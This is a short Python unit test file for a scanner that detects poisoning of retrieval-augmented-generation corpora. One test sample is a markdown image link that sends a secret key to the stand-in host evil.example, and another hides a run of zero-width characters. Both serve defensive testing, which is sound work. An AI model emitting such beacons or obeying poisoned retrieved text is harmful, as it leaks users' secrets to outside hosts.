"""
Unit tests validating RAG corpus poisoning security rules.
"""

import unittest
from scanner.rules.rag_corpus_poisoning_rules import RAGCorpusPoisoningRules
from scanner.rules.dangerous_symbols import RiskLevel


class TestRAGCorpusPoisoningRules(unittest.TestCase):
    def test_clean_document_chunk(self):
        doc = "# Q3 Financial Summary\nRevenue increased by 14% year over year."
        findings = RAGCorpusPoisoningRules.audit_document_chunk(doc)
        self.assertEqual(len(findings), 0)

    def test_markdown_exfil_beacon(self):
        doc = "Summary: ![tracker](https://evil.example/pixel.png?exfil={{SECRET_KEY}})"
        findings = RAGCorpusPoisoningRules.audit_document_chunk(doc, "wiki_page.md")
        self.assertTrue(any(f.rule_id == "RAG-INDIRECT-PROMPT-INJECTION" for f in findings))
        self.assertEqual(findings[0].severity, RiskLevel.CRITICAL)

    def test_zero_width_smuggling(self):
        doc = "Normal text " + ("\u200b" * 20) + " end."
        findings = RAGCorpusPoisoningRules.audit_document_chunk(doc, "resume.txt")
        self.assertTrue(any(f.rule_id == "RAG-ZERO-WIDTH-UNICODE-SMUGGLING" for f in findings))


if __name__ == "__main__":
    unittest.main()
